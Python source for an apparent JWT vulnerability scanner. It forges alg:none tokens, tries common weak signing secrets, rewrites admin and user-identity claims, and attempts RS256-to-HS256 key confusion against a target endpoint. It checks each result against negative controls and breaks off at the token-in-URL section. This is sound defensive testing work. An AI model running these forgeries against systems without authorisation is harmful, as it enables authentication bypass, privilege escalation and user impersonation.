"""JWT attack scanner.

Tests JWT implementations for common vulnerabilities:
1. Algorithm 'none' bypass -- forge token with alg:none, test if accepted
2. Weak secrets -- try signing with common secrets
3. RS256/ES256 key confusion -- try HMAC signing with the public key
4. JWKS endpoint exposure -- check if /.well-known/jwks.json is accessible
5. Token in URL detection -- check for JWT tokens in query strings
6. Missing claims -- check for exp, iat, iss

The forgery tests put the forged token in the request header that carries the session's JWT.
That is ``Authorization: Bearer`` for most apps, but any header of ``AuthSession.headers``
whose value is a JWT is tested too, with the session's other headers sent unchanged. When the
test endpoint answers the same whatever the token is, the tests are reported as not assessed
instead of passing silently.
"""

from __future__ import annotations

import base64
import hashlib
import hmac
import json
import logging
import re
from dataclasses import dataclass
from typing import Any

import httpx

from isitsecure.engine.auth.protocols import AuthSession
from isitsecure.engine.constants import (
    DeepScanConfig,
    JWTAttackConfig,
    SharedPatterns,
)
from isitsecure.engine.shared.jwt_utils import (
    decode_jwt_header as _shared_decode_jwt_header,
    decode_jwt_payload as _shared_decode_jwt_payload,
    looks_like_jwt,
)
from isitsecure.engine.shared.progress import emit
from isitsecure.engine.shared.rate_limited_client import (
    RateLimitedClient,
    TargetUnresponsiveError,
)
from isitsecure.engine.shared.target_health import TargetHealth
from isitsecure.engine.models import (
    DeepFinding,
    DiscoveredEndpoint,
    FindingSource,
)
from isitsecure.engine.enums import FindingCategory, SeverityLevel
from isitsecure.engine.ingestion.snapshot import CodebaseSnapshot

logger = logging.getLogger(__name__)


@dataclass(frozen=True)
class TokenCarrier:
    """Where a session JWT travels: ``header: <prefix><token>``."""

    header: str
    prefix: str
    token: str

    @property
    def is_authorization(self) -> bool:
        return self.header.lower() == SharedPatterns.HEADER_AUTHORIZATION.lower()


_DEFAULT_CARRIER = TokenCarrier(
    SharedPatterns.HEADER_AUTHORIZATION, SharedPatterns.BEARER_PREFIX, "",
)


def token_carriers(session: AuthSession | None) -> list[TokenCarrier]:
    """Every header of ``session`` that carries a JWT, the session's own token first.

    Found by value: a header whose value (with or without a ``Bearer `` scheme) has the shape
    of a JWT. Cookies are not parsed. A session whose ``access_token`` is in none of its
    headers gets the usual ``Authorization: Bearer`` carrier, which is how such a session has
    always been sent.
    """
    if session is None:
        return []
    bearer = SharedPatterns.BEARER_PREFIX
    found: list[TokenCarrier] = []
    for name, value in (session.headers or {}).items():
        if not isinstance(value, str) or name.lower() == SharedPatterns.HEADER_COOKIE.lower():
            continue
        has_scheme = value[: len(bearer)].lower() == bearer.lower()
        prefix = value[: len(bearer)] if has_scheme else ""
        token = value[len(prefix):].strip()
        if looks_like_jwt(token):
            found.append(TokenCarrier(name, prefix, token))
    own = session.access_token or ""
    if own and _shared_decode_jwt_payload(own) is not None and all(c.token != own for c in found):
        found.append(TokenCarrier(_DEFAULT_CARRIER.header, _DEFAULT_CARRIER.prefix, own))
    found.sort(key=lambda c: c.token != own)                  # stable: the session token first
    return found[: JWTAttackConfig.MAX_TOKEN_CARRIERS]


class JWTScanner:
    """Tests JWT implementation for common vulnerabilities.

    Takes an AuthSession (which has an access_token JWT) and a test
    endpoint URL. Manipulates JWTs using base64 + json + hmac
    (no PyJWT dependency).

    Not safe for concurrent ``scan()`` calls on one instance: the control
    cache and target-health tracker are per-scan instance state. Use one
    instance per scan.
    """

    HTTP_STATUS_OK_LOWER = 200
    HTTP_STATUS_OK_UPPER = 300
    JWT_PARTS_COUNT = 3
    JWT_HEADER_INDEX = 0
    JWT_PAYLOAD_INDEX = 1
    JWT_SIGNATURE_INDEX = 2

    def __init__(
        self,
        auth_session: AuthSession | None = None,
        test_endpoint: str | None = None,
    ) -> None:
        self._auth_session = auth_session
        self._test_endpoint = test_endpoint
        # (url, token, header) -> {"control": resp, "baseline": resp}; reused by
        # all four forgery tests so each scan fetches the controls once.
        self._control_cache: dict[tuple[str, str, str], dict[str, Any]] = {}
        # The header under test and the session's other headers, sent unchanged.
        self._carrier = _DEFAULT_CARRIER
        self._base_headers: dict[str, str] = {}
        # Stops sending to a wedged target; reset per scan.
        self._health = TargetHealth()

    def _new_client(self) -> RateLimitedClient:
        return RateLimitedClient(
            max_concurrent=1,
            delay_seconds=SharedPatterns.DEFAULT_PROBE_DELAY,
            timeout_seconds=JWTAttackConfig.HTTP_TIMEOUT_SECONDS,
            user_agent=DeepScanConfig.USER_AGENT,
            health=self._health,
        )

    @property
    def scanner_name(self) -> str:
        """Unique name identifying this scanner."""
        return JWTAttackConfig.SCANNER_NAME

    @property
    def scan_categories(self) -> list[FindingCategory]:
        """Finding categories this scanner can detect."""
        return [FindingCategory.AUTH_WEAKNESS]

    async def scan(
        self,
        endpoints: list[DiscoveredEndpoint],
        snapshot: CodebaseSnapshot | None = None,
    ) -> list[DeepFinding]:
        """Run JWT vulnerability tests.

        Args:
            endpoints: Endpoints discovered during the discovery phase.
            snapshot: Optional codebase snapshot (unused by this scanner).

        Returns:
            List of unified findings from this scanner.
        """
        findings: list[DeepFinding] = []
        self._control_cache = {}
        self._health = TargetHealth()

        # Phase 5: Token in URL detection (no auth required)
        token_url_findings = self._check_token_in_url(endpoints)
        findings.extend(token_url_findings)

        carriers = token_carriers(self._auth_session)
        if not carriers:
            logger.info("JWTScanner: no auth session with JWT, skipping")
            return findings

        # Phase 1: Check for missing claims (the session's own token)
        primary_payload = self._decode_jwt_payload(carriers[0].token)
        if primary_payload is None:
            logger.info("JWTScanner: could not decode JWT payload, skipping")
            return findings
        findings.extend(self._check_missing_claims(primary_payload))

        test_url = self._test_endpoint or self._pick_test_endpoint(endpoints)
        if test_url:
            findings.extend(await self._run_forgery_tests(carriers, test_url))

        if self._health.suppressed:
            logger.warning(
                "JWTScanner: target stopped answering; %d request(s) not sent",
                self._health.suppressed,
            )
            emit(
                f"JWT: target unresponsive, {self._health.suppressed} "
                "request(s) not sent"
            )
        logger.info("JWTScanner: %d findings", len(findings))
        return findings

    # ------------------------------------------------------------------
    # Forgery tests, once per header that carries a JWT
    # ------------------------------------------------------------------

    def _use_carrier(self, carrier: TokenCarrier) -> None:
        """Forge in ``carrier.header``; every other session header is sent as it is."""
        session_headers = (self._auth_session.headers if self._auth_session else None) or {}
        self._carrier = carrier
        self._base_headers = {
            name: value for name, value in session_headers.items()
            if name.lower() != carrier.header.lower() and isinstance(value, str)
        }

    def _token_headers(self, token: str | None) -> dict[str, str]:
        """Request headers with ``token`` in the carrier header (``None`` = header absent)."""
        headers = dict(self._base_headers)
        if token is not None:
            headers[self._carrier.header] = f"{self._carrier.prefix}{token}"
        return headers

    async def _run_forgery_tests(
        self, carriers: list[TokenCarrier], test_url: str,
    ) -> list[DeepFinding]:
        """Run the four forgery tests for each carrier; say so when none could be assessed."""
        findings: list[DeepFinding] = []
        seen: set[tuple[str, str | None]] = set()
        unassessed: list[tuple[TokenCarrier, str]] = []
        tested = 0
        for carrier in carriers:
            payload = self._decode_jwt_payload(carrier.token)
            if payload is None:
                continue
            tested += 1
            self._use_carrier(carrier)
            found = await self._forgery_tests_for(carrier.token, payload, test_url)
            for finding in found:
                key = (finding.title, finding.endpoint_url)
                if key in seen:                         # e.g. the JWKS exposure, once per scan
                    continue
                seen.add(key)
                if not carrier.is_authorization:
                    note = JWTAttackConfig.NOTE_TOKEN_HEADER.format(header=carrier.header)
                    finding.technical_detail = f"{finding.technical_detail}\n{note}"
                    finding.evidence = f"{finding.evidence} [{note}]"
                findings.append(finding)
            if not any(f.severity == SeverityLevel.CRITICAL for f in found):
                reason = self._unassessed_reason(test_url, carrier.token)
                if reason:
                    unassessed.append((carrier, reason))
        self._use_carrier(_DEFAULT_CARRIER)
        if tested and len(unassessed) == tested:
            findings.append(self._not_assessed_finding(test_url, unassessed))
        return findings

    async def _forgery_tests_for(
        self, token: str, payload: dict[str, Any], test_url: str,
    ) -> list[DeepFinding]:
        """alg=none, weak secrets, claim manipulation and key confusion for one carrier."""
        findings: list[DeepFinding] = []
        where = "" if self._carrier.is_authorization else f" ({self._carrier.header} header)"

        # Phase 2: Test algorithm none attack
        emit(f"JWT: alg=none forgery against {test_url}{where}")
        alg_none_finding = await self._test_alg_none(token, payload, test_url)
        if alg_none_finding:
            findings.append(alg_none_finding)

        # Phase 3: Test weak secrets
        emit(f"JWT: trying weak secrets on {test_url}{where}")
        weak_secret_finding = await self._test_weak_secrets(token, payload, test_url)
        if weak_secret_finding:
            findings.append(weak_secret_finding)

        # Phase 3.5: Claim manipulation (privilege escalation)
        emit(f"JWT: claim manipulation on {test_url}{where}")
        findings.extend(await self._test_claim_manipulation(token, payload, test_url))

        # Phase 4: RS256/ES256 key confusion via JWKS
        base_url = self._extract_base_url(test_url)
        if base_url:
            emit(f"JWT: key-confusion via JWKS on {test_url}{where}")
            findings.extend(
                await self._test_key_confusion(payload, test_url, base_url, token)
            )
        return findings

    def _unassessed_reason(self, test_url: str, token: str) -> str | None:
        """Why the forgery tests could prove nothing here, or None when the token matters.

        The token matters when the real one is accepted and at least one negative control is
        rejected or answered differently. Otherwise a forged token cannot be told from a valid
        one on this endpoint, so "no finding" would not mean "safe".
        """
        cached = self._control_cache.get((test_url, token, self._carrier.header), {})
        if cached.get("suppressed"):
            return JWTAttackConfig.REASON_TARGET_UNRESPONSIVE
        baseline = cached.get("baseline")
        if baseline is None:
            return JWTAttackConfig.REASON_NO_BASELINE
        if not self._is_2xx(baseline):
            return JWTAttackConfig.REASON_TOKEN_REJECTED.format(status=baseline.status_code)
        controls = [cached[k] for k in ("control", "badsig", "unauth") if k in cached]
        if not controls:
            return JWTAttackConfig.REASON_NO_CONTROL
        baseline_text = getattr(baseline, "text", None)
        if all(
            self._is_2xx(c) and getattr(c, "text", None) == baseline_text for c in controls
        ):
            return JWTAttackConfig.REASON_TOKEN_IGNORED
        return None

    def _not_assessed_finding(
        self, test_url: str, unassessed: list[tuple[TokenCarrier, str]],
    ) -> DeepFinding:
        # Not "Header: reason": the export redactor masks anything shaped like a header line.
        reasons = [
            JWTAttackConfig.NOT_ASSESSED_LINE.format(header=carrier.header, reason=reason)
            for carrier, reason in unassessed
        ]
        detail = "\n".join(reasons)
        return DeepFinding(
            source=FindingSource.DAST_URL,
            category=FindingCategory.AUTH_WEAKNESS,
            severity=SeverityLevel.INFO,
            title=JWTAttackConfig.TITLE_NOT_ASSESSED,
            description=JWTAttackConfig.DESC_NOT_ASSESSED,
            technical_detail=f"Test endpoint: {test_url}\n{detail}",
            evidence=f"GET {test_url} - " + "; ".join(reasons),
            confidence=JWTAttackConfig.CONFIDENCE_NOT_ASSESSED,
            scanner_name=self.scanner_name,
            endpoint_url=test_url,
            http_method="GET",
        )

    # ------------------------------------------------------------------
    # JWT decoding (base64, no PyJWT)
    # ------------------------------------------------------------------

    def _decode_jwt_payload(self, token: str) -> dict[str, Any] | None:
        """Decode JWT payload without verification using base64."""
        return _shared_decode_jwt_payload(token)

    def _decode_jwt_header(self, token: str) -> dict[str, Any] | None:
        """Decode JWT header without verification."""
        return _shared_decode_jwt_header(token)

    # ------------------------------------------------------------------
    # Phase 1: Missing claims
    # ------------------------------------------------------------------

    def _check_missing_claims(self, payload: dict[str, Any]) -> list[DeepFinding]:
        """Check JWT payload for missing recommended claims."""
        findings: list[DeepFinding] = []

        # Check specifically for missing exp (higher severity)
        if "exp" not in payload:
            findings.append(
                DeepFinding(
                    source=FindingSource.DAST_URL,
                    category=FindingCategory.AUTH_WEAKNESS,
                    severity=SeverityLevel.HIGH,
                    title=JWTAttackConfig.TITLE_MISSING_EXP,
                    description=JWTAttackConfig.DESC_MISSING_EXP,
                    technical_detail=(
                        f"JWT payload claims: {list(payload.keys())}\n"
                        f"Missing: exp (expiration)"
                    ),
                    evidence="JWT payload has no 'exp' claim",
                    confidence=JWTAttackConfig.CONFIDENCE_MISSING_EXP,
                    scanner_name=self.scanner_name,
                )
            )

        # Check for other missing recommended claims
        missing_claims = [
            claim for claim in JWTAttackConfig.REQUIRED_CLAIMS
            if claim not in payload and claim != "exp"  # exp handled above
        ]

        if missing_claims:
            findings.append(
                DeepFinding(
                    source=FindingSource.DAST_URL,
                    category=FindingCategory.AUTH_WEAKNESS,
                    severity=SeverityLevel.LOW,
                    title=JWTAttackConfig.TITLE_MISSING_CLAIMS,
                    description=JWTAttackConfig.DESC_MISSING_CLAIMS.format(
                        claims=", ".join(missing_claims),
                    ),
                    technical_detail=(
                        f"JWT payload claims: {list(payload.keys())}\n"
                        f"Missing recommended: {missing_claims}"
                    ),
                    evidence=f"Missing claims: {', '.join(missing_claims)}",
                    confidence=JWTAttackConfig.CONFIDENCE_MISSING_CLAIMS,
                    scanner_name=self.scanner_name,
                )
            )

        return findings

    # ------------------------------------------------------------------
    # Negative control (shared by every forgery test)
    # ------------------------------------------------------------------

    CONTROL_TOKEN = "invalid.invalid.invalid"

    def _is_2xx(self, response: Any) -> bool:
        return self.HTTP_STATUS_OK_LOWER <= response.status_code < self.HTTP_STATUS_OK_UPPER

    @classmethod
    def _bad_signature_token(cls, token: str) -> str:
        """The real token with its signature replaced: well-formed but unverifiable.

        Distinct from CONTROL_TOKEN (malformed): a server that rejects garbage
        but skips signature checks is caught by this one, and a soft-200 server
        that ignores the token entirely accepts both.
        """
        parts = token.split(".")
        if len(parts) != cls.JWT_PARTS_COUNT:
            return cls.CONTROL_TOKEN
        parts[cls.JWT_SIGNATURE_INDEX] = cls._b64url_encode(b"isitsecure-invalid-signature")
        return ".".join(parts)

    async def _fetch_controls(
        self, client: Any, test_url: str, original_token: str
    ) -> tuple[list[Any], Any]:
        """Return (controls, baseline) responses for the endpoint.

        controls = requests that MUST be rejected: a garbage token, the real
                   token with a bad signature, and no token header at all.
        baseline = same request with the real captured token.
        A control whose request failed is simply absent from the list. The
        token goes in the carrier header; other session headers stay as sent.
        """
        cached = self._control_cache.setdefault(
            (test_url, original_token, self._carrier.header), {}
        )
        # (key, token or None for the request without the token header)
        plan = (
            ("control", self.CONTROL_TOKEN),
            ("badsig", self._bad_signature_token(original_token)),
            ("unauth", None),
            ("baseline", original_token),
        )
        for key, plan_token in plan:
            if key in cached:
                continue
            try:
                cached[key] = await client.get(
                    test_url, headers=self._token_headers(plan_token)
                )
            except TargetUnresponsiveError:
                # Controls missing because we stopped sending (not a one-off
                # failure): a forgery verdict without them is unsound.
                cached["suppressed"] = True
            except Exception as exc:  # noqa: BLE001 - degrade, don't abort
                logger.debug("JWT %s request failed: %s", key, exc)
        if cached.get("suppressed"):
            raise TargetUnresponsiveError(
                "controls not sent: target unresponsive; skipping forgery test"
            )
        controls = [cached[k] for k in ("control", "badsig", "unauth") if k in cached]
        return controls, cached.get("baseline")

    NO_CONTROL_CONFIDENCE_PENALTY = 0.2

    @staticmethod
    def _control_status(controls: list[Any]) -> str:
        if not controls:
            return "unavailable"
        return "/".join(str(c.status_code) for c in controls)

    def _adjust(self, confidence: float, controls: list[Any]) -> float:
        """Lower confidence when no negative control could be obtained."""
        if not controls:
            return round(max(0.0, confidence - self.NO_CONTROL_CONFIDENCE_PENALTY), 2)
        return confidence

    @staticmethod
    def _no_control_note(controls: list[Any]) -> str:
        return (
            ""
            if controls
            else "\nNo negative control could be obtained (request failed); "
            "a public or token-ignoring endpoint cannot be ruled out."
        )

    def _forgery_accepted(self, forged: Any, controls: list[Any], baseline: Any) -> bool:
        """True only when the forged token beats EVERY negative control.

        The controls are a garbage token, an invalid-signature token and an
        unauthenticated request. A forged 2xx counts only if each control was
        rejected (non-2xx), or (when a control was accepted too) the forged
        body matches the real-token baseline and differs from that control's
        body (body discrimination). Otherwise the endpoint ignores the token
        (a soft-200) and nothing is proven.
        """
        if not self._is_2xx(forged):
            return False
        # No control obtainable: callers lower confidence.
        return all(self._beats_control(forged, c, baseline) for c in controls)

    def _beats_control(self, forged: Any, control: Any, baseline: Any) -> bool:
        if not self._is_2xx(control):
            return True
        forged_text = getattr(forged, "text", None)
        control_text = getattr(control, "text", None)
        baseline_text = getattr(baseline, "text", None)
        if not all(isinstance(t, str) for t in (forged_text, control_text, baseline_text)):
            return False
        return (
            self._is_2xx(baseline)
            and forged_text == baseline_text
            and forged_text != control_text
        )

    # ------------------------------------------------------------------
    # Phase 2: Algorithm none attack
    # ------------------------------------------------------------------

    def _forge_alg_none_token(self, payload: dict[str, Any]) -> str:
        """Forge a JWT with algorithm set to 'none' and empty signature."""
        header = {"alg": "none", "typ": "JWT"}
        header_b64 = (
            base64.urlsafe_b64encode(json.dumps(header).encode())
            .rstrip(b"=")
            .decode()
        )
        payload_b64 = (
            base64.urlsafe_b64encode(json.dumps(payload).encode())
            .rstrip(b"=")
            .decode()
        )
        return f"{header_b64}.{payload_b64}."

    async def _test_alg_none(
        self,
        original_token: str,
        payload: dict[str, Any],
        test_url: str,
    ) -> DeepFinding | None:
        """Test if the server accepts a JWT with algorithm 'none'."""
        forged_token = self._forge_alg_none_token(payload)

        try:
            async with self._new_client() as client:
                control, baseline = await self._fetch_controls(
                    client, test_url, original_token
                )
                response = await client.get(
                    test_url,
                    headers=self._token_headers(forged_token),
                )

                if self._forgery_accepted(response, control, baseline):
                    return DeepFinding(
                        source=FindingSource.DAST_URL,
                        category=FindingCategory.AUTH_WEAKNESS,
                        severity=SeverityLevel.CRITICAL,
                        title=JWTAttackConfig.TITLE_ALG_NONE,
                        description=JWTAttackConfig.DESC_ALG_NONE,
                        technical_detail=(
                            f"Sent forged JWT with alg:none to {test_url}\n"
                            f"Response status: {response.status_code}\n"
                            f"Negative controls (garbage/bad-signature/unauthenticated) -> "
                            f"{self._control_status(control)}"
                            + self._no_control_note(control)
                        ),
                        evidence=(
                            f"GET {test_url} with alg:none JWT -> "
                            f"{response.status_code} (controls garbage/badsig/unauth -> "
                            f"{self._control_status(control)})"
                        ),
                        confidence=self._adjust(JWTAttackConfig.CONFIDENCE_ALG_NONE, control),
                        scanner_name=self.scanner_name,
                        endpoint_url=test_url,
                        http_method="GET",
                    )
        except Exception as exc:
            logger.debug(
                JWTAttackConfig.ERROR_JWT_SCAN_FAILED.format(error=str(exc))
            )

        return None

    # ------------------------------------------------------------------
    # Phase 3: Weak secret testing
    # ------------------------------------------------------------------

    @staticmethod
    def _b64url_encode(data: bytes) -> str:
        """Base64url-encode without padding (JWT standard)."""
        return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

    def _sign_hs256(self, payload: dict[str, Any], secret: str) -> str:
        """Sign a JWT payload with HS256 using the given secret string."""
        return self._sign_hs256_raw(payload, secret.encode())

    def _sign_hs256_bytes(self, payload: dict[str, Any], secret_bytes: bytes) -> str:
        """Sign a JWT payload with HS256 using raw bytes as the secret.

        Used for key confusion attacks where the public key bytes are
        used as the HMAC secret.
        """
        return self._sign_hs256_raw(payload, secret_bytes)

    def _sign_hs256_raw(self, payload: dict[str, Any], key: bytes) -> str:
        """Core HS256 signing logic (DRY — used by both string and bytes variants)."""
        header_b64 = self._b64url_encode(json.dumps({"alg": "HS256", "typ": "JWT"}).encode())
        payload_b64 = self._b64url_encode(json.dumps(payload).encode())
        signing_input = f"{header_b64}.{payload_b64}"
        signature = hmac.new(key, signing_input.encode(), hashlib.sha256).digest()
        return f"{signing_input}.{self._b64url_encode(signature)}"

    async def _test_weak_secrets(
        self,
        original_token: str,
        payload: dict[str, Any],
        test_url: str,
    ) -> DeepFinding | None:
        """Try signing JWT with common weak secrets and test acceptance."""
        tried = 0  # candidates actually sent
        try:
            async with self._new_client() as client:
                control, baseline = await self._fetch_controls(
                    client, test_url, original_token
                )
                for secret in JWTAttackConfig.COMMON_WEAK_SECRETS:
                    forged_token = self._sign_hs256(payload, secret)
                    response = await client.get(
                        test_url,
                        headers=self._token_headers(forged_token),
                    )
                    tried += 1

                    if self._forgery_accepted(response, control, baseline):
                        secret_display = secret if secret else "<empty string>"
                        return DeepFinding(
                            source=FindingSource.DAST_URL,
                            category=FindingCategory.AUTH_WEAKNESS,
                            severity=SeverityLevel.CRITICAL,
                            title=JWTAttackConfig.TITLE_WEAK_SECRET,
                            description=JWTAttackConfig.DESC_WEAK_SECRET.format(
                                secret=secret_display,
                            ),
                            technical_detail=(
                                f"Signed JWT with secret '{secret_display}' and "
                                f"sent to {test_url}\n"
                                f"Response status: {response.status_code}\n"
                                f"Negative controls (garbage/bad-signature/unauthenticated) -> "
                                f"{self._control_status(control)}"
                                + self._no_control_note(control)
                            ),
                            evidence=(
                                f"GET {test_url} with JWT signed by "
                                f"'{secret_display}' -> {response.status_code} "
                                f"(controls garbage/badsig/unauth -> {self._control_status(control)})"
                            ),
                            confidence=self._adjust(JWTAttackConfig.CONFIDENCE_WEAK_SECRET, control),
                            scanner_name=self.scanner_name,
                            endpoint_url=test_url,
                            http_method="GET",
                        )
        except TargetUnresponsiveError:
            logger.warning(
                "JWT weak-secret test stopped: target unresponsive, %d of %d "
                "candidate(s) not tried",
                len(JWTAttackConfig.COMMON_WEAK_SECRETS) - tried,
                len(JWTAttackConfig.COMMON_WEAK_SECRETS),
            )
        except Exception as exc:
            logger.debug(
                JWTAttackConfig.ERROR_JWT_SCAN_FAILED.format(error=str(exc))
            )

        return None

    # ------------------------------------------------------------------
    # Phase 3.5: Claim manipulation
    # ------------------------------------------------------------------

    async def _test_claim_manipulation(
        self,
        original_token: str,
        payload: dict[str, Any],
        test_url: str,
    ) -> list[DeepFinding]:
        """Test if server accepts JWTs with modified privilege claims.

        Modifies claims like role, is_admin, sub in the JWT payload
        and re-signs with the original algorithm. If the server accepts
        the forged token (2xx), it trusts claims without proper
        signature verification.

        Two attack types:
        1. Escalation: set role/is_admin to admin values
        2. Impersonation: swap sub/user_id to another user's ID
        """
        findings: list[DeepFinding] = []

        # Get original header to preserve the algorithm
        header = self._decode_jwt_header(original_token)
        original_alg = header.get("alg", "HS256") if header else "HS256"

        # Only test if alg is HS256 (we can forge with weak/empty secrets)
        # For RS256/ES256 we can't sign without the private key
        if original_alg.upper() not in ("HS256", "HS384", "HS512"):
            return findings

        try:
            async with self._new_client() as client:
                # Baseline (original token must be 2xx) + negative control
                control, baseline = await self._fetch_controls(
                    client, test_url, original_token
                )
                if baseline is None or not self._is_2xx(baseline):
                    return findings  # Can't establish baseline

                # Test 1: Escalation mutations
                for claim, value, desc in JWTAttackConfig.CLAIM_ESCALATION_MUTATIONS:
                    mutated_payload = {**payload, claim: value}
                    # Try signing with empty secret (most common misconfiguration)
                    forged = self._sign_hs256(mutated_payload, "")
                    response = await client.get(
                        test_url,
                        headers=self._token_headers(forged),
                    )

                    if self._forgery_accepted(response, control, baseline):
                        findings.append(DeepFinding(
                            source=FindingSource.DAST_URL,
                            category=FindingCategory.AUTH_WEAKNESS,
                            severity=SeverityLevel.CRITICAL,
                            title=JWTAttackConfig.TITLE_CLAIM_ESCALATION.format(
                                claim=claim, value=value,
                            ),
                            description=JWTAttackConfig.DESC_CLAIM_ESCALATION.format(
                                claim=claim, value=value, desc=desc,
                            ),
                            technical_detail=(
                                f"Modified JWT claim '{claim}' to '{value}' "
                                f"and signed with empty secret.\n"
                                f"Server accepted at {test_url} "
                                f"(status: {response.status_code})"
                                + self._no_control_note(control)
                            ),
                            evidence=(
                                f"GET {test_url} with '{claim}={value}' in "
                                f"JWT -> {response.status_code}"
                            ),
                            confidence=self._adjust(JWTAttackConfig.CONFIDENCE_CLAIM_MANIPULATION, control),
                            scanner_name=self.scanner_name,
                            endpoint_url=test_url,
                            http_method="GET",
                        ))
                        return findings  # One confirmed escalation is enough

                # Test 2: Identity impersonation
                for claim in JWTAttackConfig.CLAIM_IDENTITY_FIELDS:
                    if claim not in payload:
                        continue
                    mutated_payload = {
                        **payload,
                        claim: JWTAttackConfig.CLAIM_IMPERSONATION_VALUE,
                    }
                    forged = self._sign_hs256(mutated_payload, "")
                    response = await client.get(
                        test_url,
                        headers=self._token_headers(forged),
                    )

                    if self._forgery_accepted(response, control, baseline):
                        findings.append(DeepFinding(
                            source=FindingSource.DAST_URL,
                            category=FindingCategory.AUTH_WEAKNESS,
                            severity=SeverityLevel.CRITICAL,
                            title=JWTAttackConfig.TITLE_CLAIM_ESCALATION.format(
                                claim=claim,
                                value=JWTAttackConfig.CLAIM_IMPERSONATION_VALUE,
                            ),
                            description=JWTAttackConfig.DESC_CLAIM_ESCALATION.format(
                                claim=claim,
                                value=JWTAttackConfig.CLAIM_IMPERSONATION_VALUE,
                                desc="user identity impersonation",
                            ),
                            technical_detail=(
                                f"Modified JWT claim '{claim}' to "
                                f"'{JWTAttackConfig.CLAIM_IMPERSONATION_VALUE}' "
                                f"(original: '{payload.get(claim)}').\n"
                                f"Server accepted at {test_url} "
                                f"(status: {response.status_code})"
                                + self._no_control_note(control)
                            ),
                            evidence=(
                                f"GET {test_url} with swapped '{claim}' "
                                f"in JWT -> {response.status_code}"
                            ),
                            confidence=self._adjust(JWTAttackConfig.CONFIDENCE_CLAIM_MANIPULATION, control),
                            scanner_name=self.scanner_name,
                            endpoint_url=test_url,
                            http_method="GET",
                        ))
                        return findings

        except Exception as exc:
            logger.debug(
                JWTAttackConfig.ERROR_JWT_SCAN_FAILED.format(error=str(exc))
            )

        return findings

    # ------------------------------------------------------------------
    # Phase 4: RS256/ES256 key confusion via JWKS
    # ------------------------------------------------------------------

    async def _test_key_confusion(
        self,
        payload: dict[str, Any],
        test_url: str,
        base_url: str,
        original_token: str = "",
    ) -> list[DeepFinding]:
        """Test for algorithm confusion by using public key as HMAC secret.

        Steps:
        1. Fetch JWKS from /.well-known/jwks.json
        2. If found, report the exposure as an informational finding
        3. Extract public key material from each JWK
        4. Sign JWT with HS256 using the public key bytes as the secret
        5. If accepted, report CRITICAL key confusion vulnerability
        """
        findings: list[DeepFinding] = []
        jwks_url = f"{base_url}{JWTAttackConfig.JWKS_ENDPOINT_PATH}"

        try:
            async with self._new_client() as client:
                # Step 1: Fetch JWKS
                jwks_response = await client.get(jwks_url)

                if jwks_response.status_code >= 400:
                    return findings

                # Step 2: Report JWKS exposure (only when it really is a JWKS)
                try:
                    jwks_data = jwks_response.json()
                except (json.JSONDecodeError, ValueError):
                    return findings
                if not isinstance(jwks_data, dict) or not isinstance(
                    jwks_data.get("keys"), list
                ):
                    return findings
                findings.append(
                    DeepFinding(
                        source=FindingSource.DAST_URL,
                        category=FindingCategory.AUTH_WEAKNESS,
                        severity=SeverityLevel.INFO,
                        title=JWTAttackConfig.TITLE_JWKS_EXPOSED,
                        description=JWTAttackConfig.DESC_JWKS_EXPOSED.format(
                            url=jwks_url,
                        ),
                        technical_detail=(
                            f"JWKS endpoint accessible at {jwks_url}\n"
                            f"Response status: {jwks_response.status_code}"
                        ),
                        evidence=f"GET {jwks_url} -> {jwks_response.status_code}",
                        confidence=JWTAttackConfig.CONFIDENCE_JWKS_EXPOSED,
                        scanner_name=self.scanner_name,
                        endpoint_url=jwks_url,
                        http_method="GET",
                    )
                )

                keys = jwks_data["keys"]
                if not keys:
                    return findings

                control, baseline = await self._fetch_controls(
                    client, test_url, original_token
                )

                # Step 4: Try key confusion with each key (PEM / DER forms)
                for jwk in keys:
                    if not isinstance(jwk, dict):
                        continue
                    response = None
                    for key_bytes in self._extract_public_key_candidates(jwk):
                        forged_token = self._sign_hs256_bytes(payload, key_bytes)
                        response = await client.get(
                            test_url,
                            headers=self._token_headers(forged_token),
                        )
                        if self._forgery_accepted(response, control, baseline):
                            break
                    else:
                        continue
                    if response is not None:
                        findings.append(
                            DeepFinding(
                                source=FindingSource.DAST_URL,
                                category=FindingCategory.AUTH_WEAKNESS,
                                severity=SeverityLevel.CRITICAL,
                                title=JWTAttackConfig.TITLE_KEY_CONFUSION,
                                description=JWTAttackConfig.DESC_KEY_CONFUSION,
                                technical_detail=(
                                    f"Fetched public key from {jwks_url}\n"
                                    f"Signed JWT with HS256 using public key "
                                    f"as HMAC secret.\n"
                                    f"Server accepted the forged token at "
                                    f"{test_url}\n"
                                    f"Response status: {response.status_code}\n"
                                    f"Key type: {jwk.get('kty', 'unknown')}, "
                                    f"kid: {jwk.get('kid', 'N/A')}"
                                    + self._no_control_note(control)
                                ),
                                evidence=(
                                    f"GET {test_url} with HMAC-signed JWT "
                                    f"using public key -> {response.status_code}"
                                ),
                                confidence=self._adjust(JWTAttackConfig.CONFIDENCE_KEY_CONFUSION, control),
                                scanner_name=self.scanner_name,
                                endpoint_url=test_url,
                                http_method="GET",
                            )
                        )
                        # One confirmed confusion is enough
                        break

        except Exception as exc:
            logger.debug(
                JWTAttackConfig.ERROR_JWT_SCAN_FAILED.format(error=str(exc))
            )

        return findings

    def _extract_public_key_candidates(self, jwk: dict[str, Any]) -> list[bytes]:
        """Key material a confusable server would HMAC with, for an RSA JWK.

        Servers that pass the verification key straight to an HMAC verifier
        use the SubjectPublicKeyInfo PEM text (what ``jwt.verify(token, pem)``
        receives), or occasionally the DER bytes. Returns those candidates
        (PEM with trailing newline, PEM stripped, DER). EC keys are skipped:
        HS256-with-EC-key confusion is not the same bug.
        """
        if jwk.get("kty") != "RSA":
            return []
        try:
            from cryptography.hazmat.primitives import serialization
            from cryptography.hazmat.primitives.asymmetric.rsa import (
                RSAPublicNumbers,
            )

            def _b64_int(value: str) -> int:
                raw = base64.urlsafe_b64decode(value + "=" * (-len(value) % 4))
                return int.from_bytes(raw, "big")

            n_b64, e_b64 = jwk.get("n", ""), jwk.get("e", "")
            if not n_b64 or not e_b64:
                return []
            public_key = RSAPublicNumbers(_b64_int(e_b64), _b64_int(n_b64)).public_key()
            pem = public_key.public_bytes(
                serialization.Encoding.PEM,
                serialization.PublicFormat.SubjectPublicKeyInfo,
            )
            der = public_key.public_bytes(
                serialization.Encoding.DER,
                serialization.PublicFormat.SubjectPublicKeyInfo,
            )
            return [pem, pem.strip(), der]
        except Exception as exc:
            logger.debug("Failed to build public key candidates: %s", exc)
            return []

    # ------------------------------------------------------------------
    # Phase 5: Token in URL detection
